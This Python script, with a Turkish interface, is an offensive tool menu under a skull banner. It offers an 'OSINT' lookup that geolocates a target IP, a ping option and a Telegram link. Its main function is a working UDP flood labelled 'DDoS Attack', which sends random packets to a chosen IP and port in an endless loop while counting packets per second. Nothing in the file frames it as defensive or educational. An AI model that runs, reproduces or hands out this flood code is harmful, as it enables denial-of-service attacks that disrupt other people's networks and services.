import socket
import time
import random
import webbrowser
import sys
import os
import requests
import subprocess

def screen_clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_custom_banner():
    # Parlak Yeşil (Matrix Style)
    GREEN = "\033[1;32m"
    RESET = "\033[0m"
    
    # Senin gönderdiğin Braille Skull Banner
    banner = [
        "⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠁⠀⠀⠈⠉⠙⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⣿⣿⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⢀⣠⣤⣤⣤⣤⣄⠀⠀⠀⠹⣿⣿⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⣿⠁⠀⠀⠀⠀⠾⣿⣿⣿⣿⠿⠛⠉⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⡏⠀⠀⠀⣤⣶⣤⣉⣿⣿⡯⣀⣴⣿⡗⠀⠀⠀⠀⣿⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⡈⠀⠀⠉⣿⣿⣶⡉⠀⠀⣀⡀⠀⠀⠀⢻⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⡇⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇⠀⠀⠀⢸⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠉⢉⣽⣿⠿⣿⡿⢻⣯⡍⢁⠄⠀⠀⠀⣸⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠐⡀⢉⠉⠀⠠⠀⢉⣉⠀⡜⠀⠀⠀⠀⣿⣿⣿⣿⣿",
        "⣿⣿⣿⣿⣿⣿⠿⠁⠀⠀⠀⠘⣤⣭⣟⠛⠛⣉⣁⡜⠀⠀⠀⠀⠀⠛⠿⣿⣿⣿",
        "⡿⠟⠛⠉⠉⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⡀⠀⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉",
        "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠁⠀⠁"
    ]
    
    print(GREEN)
    for line in banner:
        print(line)
    print("      --- AYDINLIK ICIN CALISANLAR ---" + RESET)

def osint_sorgu():
    screen_clear()
    print_custom_banner()
    print("\n\033[1;35m[📌 OSINT SORGU]\033[0m")
    ip = input("Hedef IP: ")
    try:
        data = requests.get(f"http://ip-api.com/json/{ip}", timeout=5).json()
        if data['status'] == 'success':
            print(f"\n\033[1;32m[+] Konum: {data.get('city')}, {data.get('country')}")
            print(f"[+] ISP: {data.get('isp')}\033[0m")
        else:
            print("\033[1;31m[!] Bilgi bulunamadı.\033[0m")
    except:
        print("\033[1;31m[!] Bağlantı hatası.\033[0m")
    input("\nMenü için ENTER...")

def ddos_attack():
    screen_clear()
    print_custom_banner()
    try:
        targt = input("\n\033[1;32mTARGET IP : \033[0m")
        prot = int(input("\033[1;32mPORT      : \033[0m"))
        size = int(input("\033[1;32mBYTE SIZE : \033[0m"))
        
        client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        bytes_data = random._urandom(size)
        
        screen_clear()
        print_custom_banner()
        print(f"\033[1;31m[!] SALDIRI AKTİF -> {targt}\033[0m\n")
        
        sent = 0
        start_time = time.time()
        while True:
            client.sendto(bytes_data, (targt, prot))
            sent += 1
            if (time.time() - start_time) >= 0.1:
                pps = sent / (time.time() - start_time)
                sys.stdout.write(f"\r\033[1;32m[+] Paket: {sent} | Hız: {int(pps)} Pkt/Sn\033[0m")
                sys.stdout.flush()
    except KeyboardInterrupt:
        print("\n\n\033[1;31m[!] Durduruldu.\033[0m")
        time.sleep(1)

def main():
    while True:
        screen_clear()
        print_custom_banner()
        print("\n\033[1;37m [1] DDoS Attack 🌐")
        print(" [2] OSINT Sorgu 📌")
        print(" [3] Ping Gönder 🔱")
        print(" [4] Telegram")
        print(" [5] Çıkış\033[0m")
        
        secim = input("\nSeçiminiz > ")
        if secim == "1": ddos_attack()
        elif secim == "2": osint_sorgu()
        elif secim == "3":
            ip = input("IP: ")
            subprocess.call(['ping', '-c', '4', ip] if os.name != 'nt' else ['ping', '-n', '4', ip])
            input("\nENTER...")
        elif secim == "4": webbrowser.open("https://t.me/a3kr4p")
        elif secim == "5": sys.exit()

if __name__ == "__main__":
    main()
